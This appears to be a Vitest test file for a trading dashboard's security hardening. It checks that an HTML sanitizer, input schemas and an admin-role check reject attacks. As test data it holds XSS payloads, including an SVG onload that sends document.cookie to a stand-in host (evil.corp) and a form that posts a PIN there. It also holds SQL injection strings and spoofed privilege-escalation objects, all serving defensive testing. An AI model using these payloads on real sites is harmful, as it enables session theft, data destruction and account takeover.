import React from 'react';
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { sanitizeText, sanitizeHtml } from '../../src/lib/sanitize';
import {
  TickerSchema,
  CapitalSchema,
  PinSchema,
  ExchangeStatusSchema,
  ScannerRadarSchema
} from '../../src/lib/schemas';
import { hasAdminPrivilege } from '../../src/context/AuthContext';

describe('Adversarial Quality Challenge - Milestone 2 Security Hardening', () => {

  // =========================================================================
  // 1. ADVERSARIAL PROBING: XSS Sanitization Engine (sanitize.js)
  // =========================================================================
  describe('1. XSS Vector Injections & Boundary Sanitization', () => {
    describe('sanitizeText: Complete HTML/Script Stripping', () => {
      it('defangs standard script execution payloads and tags', () => {
        const payload = '<script>alert("XSS")</script>';
        expect(sanitizeText(payload)).toBe('');
      });

      it('defangs case-mutated script payloads', () => {
        const payload = '<sCrIpT>alert(document.cookie)</sCrIpT>';
        expect(sanitizeText(payload)).toBe('');
        const payloadUpper = '<SCRIPT SRC="https://evil.corp/pwn.js"></SCRIPT>';
        expect(sanitizeText(payloadUpper)).toBe('');
      });

      it('defangs recursive and nested tag injection attempts without script execution', () => {
        const payload = '<scr<script>ipt>alert(1)</script>';
        const result = sanitizeText(payload);
        // Script tag is completely removed; cannot be executed by the browser engine
        expect(result).not.toContain('<script');
        expect(result).not.toContain('</script>');
      });

      it('defangs image and media tag onerror handlers while retaining safe text', () => {
        const payload = '<img src="invalid_img" onerror="alert(window.origin)" />Titan Signal';
        expect(sanitizeText(payload)).toBe('Titan Signal');
      });

      it('defangs SVG onload, stripping SVG subtree and malicious handlers', () => {
        const svgPayload = '<svg onload="fetch(\'https://evil.corp/\'+document.cookie)">Watchlist</svg>';
        // DOMPurify strips SVG tag and contents entirely under plain-text rules
        expect(sanitizeText(svgPayload)).not.toContain('onload');
        expect(sanitizeText(svgPayload)).not.toContain('<svg');

        const bodyPayload = '<body onload="alert(1)">Dashboard</body>';
        expect(sanitizeText(bodyPayload)).toBe('Dashboard');
      });

      it('defangs inline javascript: pseudoprotocol links', () => {
        const payload = '<a href="javascript:alert(1)">Execute Kelly Sizing</a>';
        expect(sanitizeText(payload)).toBe('Execute Kelly Sizing');
      });

      it('defangs HTML entities and obfuscated JS URI schemes', () => {
        const payload = '<a href="jav&#x09;ascript:alert(1)">Malicious Click</a>';
        expect(sanitizeText(payload)).toBe('Malicious Click');
      });

      it('neutralizes object, embed, iframe and form injection payloads', () => {
        const objPayload = '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Secured</object>';
        expect(sanitizeText(objPayload)).not.toContain('<object');
        expect(sanitizeText(objPayload)).not.toContain('data:text/html');

        const iframePayload = '<iframe src="javascript:alert(1)">Injected</iframe>';
        expect(sanitizeText(iframePayload)).not.toContain('<iframe');
        expect(sanitizeText(iframePayload)).not.toContain('javascript:');

        const formPayload = '<form action="https://evil.corp/steal"><input name="pin" value="1234"/>Sovereign</form>';
        expect(sanitizeText(formPayload)).not.toContain('<form');
        expect(sanitizeText(formPayload)).not.toContain('<input');
      });

      it('handles adversarial edge inputs: null, undefined, numbers, objects, booleans', () => {
        expect(sanitizeText(null)).toBe('');
        expect(sanitizeText(undefined)).toBe('');
        expect(sanitizeText(0)).toBe('0');
        expect(sanitizeText(12345.67)).toBe('12345.67');
        expect(sanitizeText(false)).toBe('false');
        expect(sanitizeText({ toString: () => '<script>alert(1)</script>Safe' })).toBe('Safe');
      });
    });

    describe('sanitizeHtml: Safe Markup Allowlist & Event Handler Neutralization', () => {
      it('permits authorized semantic typography while stripping malicious scripts', () => {
        const payload = '<p>Conviction: <strong>HIGH</strong>. <code>Kelly: 0.5</code></p><script>alert(1)</script>';
        const sanitized = sanitizeHtml(payload);
        expect(sanitized).toContain('<strong>HIGH</strong>');
        expect(sanitized).toContain('<code>Kelly: 0.5</code>');
        expect(sanitized).not.toContain('<script>');
        expect(sanitized).not.toContain('alert(1)');
      });

      it('strips all event handler attributes (onerror, onclick, onload, onmouseover, onfocus, onblur, onkeydown)', () => {
        const payload = '<span onclick="alert(1)" onmouseover="alert(2)" onfocus="alert(3)" onkeydown="alert(4)">Safe Label</span>';
        const sanitized = sanitizeHtml(payload);
        expect(sanitized).not.toContain('onclick');
        expect(sanitized).not.toContain('onmouseover');
        expect(sanitized).not.toContain('onfocus');
        expect(sanitized).not.toContain('onkeydown');
        expect(sanitized).toContain('Safe Label');
      });

      it('strictly forbids iframe, object, embed, form, input, button, base tags', () => {
        const payload = `
          <div>
            <iframe src="https://evil.com"></iframe>
            <embed src="https://evil.com/exploit.swf" />
            <form action="/login"><button>Click</button></form>
            <base href="https://evil.com/" />
            <p>Institutional Telemetry</p>
          </div>
        `;
        const sanitized = sanitizeHtml(payload);
        expect(sanitized).not.toContain('<iframe');
        expect(sanitized).not.toContain('<embed');
        expect(sanitized).not.toContain('<form');
        expect(sanitized).not.toContain('<button');
        expect(sanitized).not.toContain('<base');
        expect(sanitized).toContain('<p>Institutional Telemetry</p>');
      });

      it('safely handles null and undefined HTML inputs', () => {
        expect(sanitizeHtml(null)).toBe('');
        expect(sanitizeHtml(undefined)).toBe('');
      });
    });
  });

  // =========================================================================
  // 2. ADVERSARIAL PROBING: Runtime Zod Schemas (schemas.js)
  // =========================================================================
  describe('2. Zod Runtime Schema Boundary & Attack Injections', () => {
    describe('TickerSchema Adversarial Validation', () => {
      it('accepts valid institutional tickers and normalizes casing/whitespace', () => {
        expect(TickerSchema.parse('bhp')).toBe('BHP');
        expect(TickerSchema.parse('  cba  ')).toBe('CBA');
        expect(TickerSchema.parse('BRK.B')).toBe('BRK.B');
        expect(TickerSchema.parse('WA1')).toBe('WA1');
        expect(TickerSchema.parse('360.AX')).toBe('360.AX');
      });

      it('rejects length boundary violations (0 chars or >10 chars)', () => {
        expect(() => TickerSchema.parse('')).toThrow(/Ticker required/);
        expect(() => TickerSchema.parse('   ')).toThrow(/Ticker required/);
        expect(() => TickerSchema.parse('ABCDEFGHIJK')).toThrow(/Ticker too long/); // 11 chars
      });

      it('rejects SQL injection vectors in ticker parameter', () => {
        expect(() => TickerSchema.parse("BHP' OR '1'='1")).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP; DROP TABLE users;--')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('UNION SELECT 1,2,3')).toThrow(/Invalid ticker format/);
      });

      it('rejects XSS and HTML tag vectors in ticker parameter', () => {
        expect(() => TickerSchema.parse('<script>')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP<IMG>')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('<svg/onload=alert(1)>')).toThrow();
      });

      it('rejects special chars, delimiter exploits, embedded whitespace and control characters', () => {
        expect(() => TickerSchema.parse('BHP$US')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP/AX')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP-AU')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP\x00')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP ASX')).toThrow(/Invalid ticker format/);
        expect(() => TickerSchema.parse('BHP\nASX')).toThrow(/Invalid ticker format/);
      });

      it('normalizes trailing/leading whitespace/newlines but preserves single valid token', () => {
        // .trim() safely strips leading/trailing newlines or whitespace from clipboard pastes
        expect(TickerSchema.parse('BHP\n')).toBe('BHP');
        expect(TickerSchema.parse('\tCBA\t')).toBe('CBA');
      });

      it('rejects non-string types', () => {
        expect(() => TickerSchema.parse(null)).toThrow();
        expect(() => TickerSchema.parse(undefined)).toThrow();
        expect(() => TickerSchema.parse(1234)).toThrow();
        expect(() => TickerSchema.parse({})).toThrow();
      });
    });

    describe('CapitalSchema Boundary & Coercion Resistance', () => {
      it('accepts exact lower ($1,000) and upper ($10,000,000) boundaries', () => {
        expect(CapitalSchema.parse(1000)).toBe(1000);
        expect(CapitalSchema.parse('1000')).toBe(1000);
        expect(CapitalSchema.parse(10000000)).toBe(10000000);
        expect(CapitalSchema.parse('10000000')).toBe(10000000);
        expect(CapitalSchema.parse(25000)).toBe(25000);
      });

      it('rejects below lower boundary ($999.99, 0, negative values)', () => {
        expect(() => CapitalSchema.parse(999.99)).toThrow(/Minimum capital pot is \$1,000/);
        expect(() => CapitalSchema.parse(999)).toThrow(/Minimum capital pot is \$1,000/);
        expect(() => CapitalSchema.parse(0)).toThrow(/Minimum capital pot is \$1,000/);
        expect(() => CapitalSchema.parse(-1)).toThrow(/Minimum capital pot is \$1,000/);
        expect(() => CapitalSchema.parse(-50000)).toThrow(/Minimum capital pot is \$1,000/);
      });

      it('rejects above upper boundary ($10,000,000.01 and beyond)', () => {
        expect(() => CapitalSchema.parse(10000000.01)).toThrow(/Maximum capital pot is \$10,000,000/);
        expect(() => CapitalSchema.parse(10000001)).toThrow(/Maximum capital pot is \$10,000,000/);
        expect(() => CapitalSchema.parse(1e9)).toThrow(/Maximum capital pot is \$10,000,000/);
      });

      it('rejects non-finite values (Infinity, -Infinity, NaN)', () => {
        expect(() => CapitalSchema.parse(Infinity)).toThrow();
        expect(() => CapitalSchema.parse(-Infinity)).toThrow();
        expect(() => CapitalSchema.parse(NaN)).toThrow();
      });

      it('rejects malformed text, empty strings, and type confusion', () => {
        expect(() => CapitalSchema.parse('invalid')).toThrow();
        expect(() => CapitalSchema.parse('')).toThrow(); // Number('') is 0, fails min(1000)
        expect(() => CapitalSchema.parse(null)).toThrow(); // Number(null) is 0, fails min(1000)
        expect(() => CapitalSchema.parse(undefined)).toThrow();
      });
    });

    describe('PinSchema Adversarial Validation', () => {
      it('accepts exact 4, 5, and 6 numeric digit PINs', () => {
        expect(PinSchema.parse('0000')).toBe('0000');
        expect(PinSchema.parse('1234')).toBe('1234');
        expect(PinSchema.parse('12345')).toBe('12345');
        expect(PinSchema.parse('999999')).toBe('999999');
      });

      it('normalizes leading and trailing whitespace', () => {
        expect(PinSchema.parse('  1234  ')).toBe('1234');
      });

      it('rejects underlength and overlength PINs', () => {
        expect(() => PinSchema.parse('')).toThrow(/PIN must be 4 to 6 numeric digits/);
        expect(() => PinSchema.parse('1')).toThrow();
        expect(() => PinSchema.parse('12')).toThrow();
        expect(() => PinSchema.parse('123')).toThrow();
        expect(() => PinSchema.parse('1234567')).toThrow(); // 7 digits
        expect(() => PinSchema.parse('1234567890')).toThrow();
      });

      it('rejects alphanumeric, floating-point, negative, and hex strings', () => {
        expect(() => PinSchema.parse('123a')).toThrow();
        expect(() => PinSchema.parse('abcd')).toThrow();
        expect(() => PinSchema.parse('12.34')).toThrow();
        expect(() => PinSchema.parse('-1234')).toThrow();
        expect(() => PinSchema.parse('+1234')).toThrow();
        expect(() => PinSchema.parse('0x1234')).toThrow();
        expect(() => PinSchema.parse('12 34')).toThrow(); // Internal space
      });

      it('rejects non-string raw numbers or null/undefined', () => {
        expect(() => PinSchema.parse(1234)).toThrow(); // Must be string
        expect(() => PinSchema.parse(null)).toThrow();
        expect(() => PinSchema.parse(undefined)).toThrow();
      });
    });

    describe('ExchangeStatusSchema & ScannerRadarSchema', () => {
      it('validates compliant exchange status and permits passthrough fields safely', () => {
        const payload = {
          exchange: 'ASX',
          status: 'ONLINE',
          latency_ms: 12.4,
          timestamp: '2026-11-25T08:00:00Z',
          extra_diagnostic: 'telemetry_node_alpha'
        };
        const parsed = ExchangeStatusSchema.parse(payload);
        expect(parsed.exchange).toBe('ASX');
        expect(parsed.extra_diagnostic).toBe('telemetry_node_alpha');
      });

      it('rejects exchange payloads missing required fields or having negative latency', () => {
        expect(() => ExchangeStatusSchema.parse({ status: 'ONLINE' })).toThrow(); // missing exchange
        expect(() => ExchangeStatusSchema.parse({ exchange: 'ASX', latency_ms: -5 })).toThrow(); // missing status, negative latency
      });

      it('rejects ScannerRadar items with zero or negative price or invalid tickers', () => {
        expect(() => ScannerRadarSchema.parse({ ticker: 'BHP', price: 0 })).toThrow(/Price must be positive/);
        expect(() => ScannerRadarSchema.parse({ ticker: 'BHP', price: -10.5 })).toThrow(/Price must be positive/);
        expect(() => ScannerRadarSchema.parse({ ticker: '<script>', price: 10 })).toThrow();
        expect(() => ScannerRadarSchema.parse({ ticker: 'TOOLONGTICKER123', price: 10 })).toThrow();
      });
    });
  });

  // =========================================================================
  // 3. ADVERSARIAL PROBING: Cryptographic RBAC & Privilege Escalation (AuthContext.jsx)
  // =========================================================================
  describe('3. Cryptographic RBAC & Zero-Trust Privilege Escalation Probing', () => {
    it('STRICTLY grants admin privileges ONLY to app_metadata roles of SUPERADMIN or ADMIN', () => {
      expect(hasAdminPrivilege({ app_metadata: { role: 'SUPERADMIN' } })).toBe(true);
      expect(hasAdminPrivilege({ app_metadata: { role: 'ADMIN' } })).toBe(true);
    });

    it('DENIES privilege escalation via client-controlled user_metadata spoofing', () => {
      // Vector 1: Attacker modifies their user_metadata profile
      const userSpoofedMetadata = {
        id: 'attacker-uuid-1',
        email: 'attacker@evil.corp',
        user_metadata: { role: 'SUPERADMIN' },
        app_metadata: { role: 'CLIENT' }
      };
      expect(hasAdminPrivilege(userSpoofedMetadata)).toBe(false);

      // Vector 2: User metadata ADMIN spoof with missing app_metadata
      const userMetadataOnly = {
        id: 'attacker-uuid-2',
        email: 'attacker@evil.corp',
        user_metadata: { role: 'ADMIN' }
      };
      expect(hasAdminPrivilege(userMetadataOnly)).toBe(false);
    });

    it('DENIES privilege escalation via hardcoded legacy email address (mrpswebster@gmail.com)', () => {
      // Vector 1: Legacy email with CLIENT role
      const legacyUserClient = {
        id: 'user-uuid-3',
        email: 'mrpswebster@gmail.com',
        app_metadata: { role: 'CLIENT' }
      };
      expect(hasAdminPrivilege(legacyUserClient)).toBe(false);

      // Vector 2: Legacy email with empty app_metadata
      const legacyUserEmpty = {
        id: 'user-uuid-4',
        email: 'mrpswebster@gmail.com',
        app_metadata: {}
      };
      expect(hasAdminPrivilege(legacyUserEmpty)).toBe(false);

      // Vector 3: Legacy email without any app_metadata
      const legacyUserBare = {
        id: 'user-uuid-5',
        email: 'mrpswebster@gmail.com'
      };
      expect(hasAdminPrivilege(legacyUserBare)).toBe(false);

      // Vector 4: Legacy email with user_metadata SUPERADMIN injection
      const legacyUserInjected = {
        id: 'user-uuid-6',
        email: 'mrpswebster@gmail.com',
        user_metadata: { role: 'SUPERADMIN' }
      };
      expect(hasAdminPrivilege(legacyUserInjected)).toBe(false);
    });

    it('DENIES privilege escalation via case mutation in app_metadata.role', () => {
      expect(hasAdminPrivilege({ app_metadata: { role: 'superadmin' } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 'admin' } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 'Superadmin' } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 'Admin' } })).toBe(false);
    });

    it('DENIES privilege escalation via array or object role injection', () => {
      expect(hasAdminPrivilege({ app_metadata: { role: ['SUPERADMIN'] } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: { role: 'SUPERADMIN' } } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: true } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 1 } })).toBe(false);
    });

    it('DENIES privilege for standard institutional client roles', () => {
      expect(hasAdminPrivilege({ app_metadata: { role: 'CLIENT' } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 'CLIENT_VIEWER' } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 'OPERATOR' } })).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: { role: 'ANALYST' } })).toBe(false);
    });

    it('DENIES privilege for malformed or nullish user structures', () => {
      expect(hasAdminPrivilege(null)).toBe(false);
      expect(hasAdminPrivilege(undefined)).toBe(false);
      expect(hasAdminPrivilege({})).toBe(false);
      expect(hasAdminPrivilege([])).toBe(false);
      expect(hasAdminPrivilege('SUPERADMIN')).toBe(false);
      expect(hasAdminPrivilege(12345)).toBe(false);
      expect(hasAdminPrivilege({ app_metadata: null })).toBe(false);
    });
  });
});
